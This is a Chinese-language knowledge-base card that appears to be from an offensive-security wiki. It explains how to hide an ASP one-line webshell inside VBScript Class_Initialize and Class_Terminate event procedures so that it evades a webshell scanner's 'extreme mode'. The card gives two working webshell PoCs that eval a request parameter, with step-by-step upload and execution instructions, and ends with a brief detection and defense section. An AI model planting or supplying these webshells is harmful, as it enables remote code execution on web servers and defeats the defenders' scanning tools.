---
id: web-dotnet-iis-asp-webshell-class-event-eval-bypass
title: ASP 一句话改用 VBScript 类事件执行：Class_Initialize / Class_Terminate 子过程内 eval 请求参数，绕过某 Webshell 查杀器的极限模式
type: scenario
domain: web
path: web/dotnet/iis
technique: asp-webshell-class-event-eval-scanner-bypass
tags:
- web
- asp
- iis
- webshell
- av-evasion
- vbscript-class
- defense-evasion
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1459
  verified_at: '2026-12-21T06:25:44+08:00'
  notes: 已对照原文与图12核对：Class_Initialize / Class_Terminate 内 eval    (request(...))（eval 与括号间多空格）、Set X = New Cls / Set X = Nothing 触发、极限模式下扫描 2 文件发现木马 0 个（图12）、通用模式下失效并另用编码方案，均与原文一致；作者 ID 已替换为 pwd/Cls、产品名未入卡；domain=web 与 path 首段一致；dedup 无同链既有卡。
url: /docs/web/dotnet/iis/web-dotnet-iis-asp-webshell-class-event-eval-bypass/
draft: false
kb_aliases:
- VBScript 类事件 eval 绕过
- Class_Initialize 一句话
- Class_Terminate 一句话
- ASP 类初始化事件木马
- ASP 极限模式绕过
---

## 一句话结论

把 `eval (request("密码"))` 放进 VBScript 类的 `Class_Initialize` 或 `Class_Terminate` 事件过程里，用 `Set X = New Cls`（或 `Set X = Nothing`）在实例化/销毁时触发执行，正文里不出现 `eval request(...)` 这种一行连续特征。原文用这种写法绕过某 IIS Webshell 查杀器的“极限模式”（查杀结果：扫描 2 个文件、发现木马 0 个）。

## 原理

- VBScript 类的事件过程在对象创建（`Class_Initialize`）与销毁（`Class_Terminate`）时自动调用；把 `eval` 挪进事件子过程，并把写法改为 `eval    (request("密码"))`（eval 与括号之间加多个空格），静态正则看不到 `eval request(` 的连续形态。
- 原文该查杀器有两种查杀模式：
  - “极限模式”：上述两个类事件一句话都能绕过（控制台扫描 2 个文件发现 0 木马，图 12）；
  - “通用模式”：切到通用模式后，类事件写法失效。
- 通用模式下的进一步绕过（Chr 偏移编码 + 解码函数）见关联卡。
- 边界：只绕过“极限模式”或未覆盖类事件过程的规则；执行依赖请求参数被 eval 当 VBScript 代码解析；对做了语法级分析的检测无效。

## 触发条件

- IIS 经典 ASP 站点，可写入 .asp 到可执行目录。
- 目标查杀器运行在“极限模式”或规则未覆盖 VBScript 类事件过程。
- 攻击者能通过请求参数提供要执行的 VBScript。

## 利用步骤

1. 定义一个 VBScript 类，在 `Class_Initialize` 事件过程中放入 `eval    (request("密码"))`。
2. 用 `Set X = New <类名>` 触发实例化（走 `Class_Initialize`）；或用 `Class_Terminate` + `Set X = Nothing` 触发销毁。
3. 上传 .asp 到站点可执行目录。
4. 客户端请求带 `密码` 参数（值为 VBScript 代码），验证执行；用查杀器“极限模式”复扫应为 0 检出。

## PoC

类初始化事件：

```asp
<%
Class Cls
  Private Sub Class_Initialize
    eval    (request("pwd"))
  End Sub
End Class

Set X = New Cls
%>
```

类卸载事件：

```asp
<%
Class Cls
  Private Sub class_terminate
    eval    (request("pwd"))
  End Sub
End Class

Set X = New Cls
Set X = Nothing
%>
```

（原文密码字段为作者 ID，此处以 `pwd` 代替。）

## 变体与关联

- 同篇“通用模式”绕过：Chr 偏移编码 + Function 解码 + Execute（bypass-all）：[[web-dotnet-iis-asp-webshell-chr-offset-percent-decode-execute-bypass]]。
- `<!--"-->` 注释夹双引号绕过：[[web-dotnet-iis-asp-webshell-html-comment-quote-fuzz-bypass]]。
- `'%>` 截断 + `<%%>` 垃圾填充绕过：[[web-dotnet-iis-asp-webshell-quote-tag-truncation-garbage-fill-bypass]]；其尾部也出现 `Set X = New <Class>` 触发类事件。
- ScriptControl COM 方案：[[web-dotnet-iis-asp-scriptcontrol-createobject-addobject-webshell]]。
- 已有通用 ASP 免杀卡：[[web-dotnet-iis-asp-webshell-execute-obfuscation]]。

## 检测与防御

- 查杀器需将类实例化与事件过程关联分析（类名 → 事件子过程 → eval）；把 `eval` 与括号间的空白归一化后再匹配。
- 语法级/数据流分析（Request → Eval/Execute）替代正则；扫描时还原大小写、空白与注释。
- Web 目录禁止写脚本；移除不需要的 asp.dll 映射；文件监控 + 请求参数执行监控。
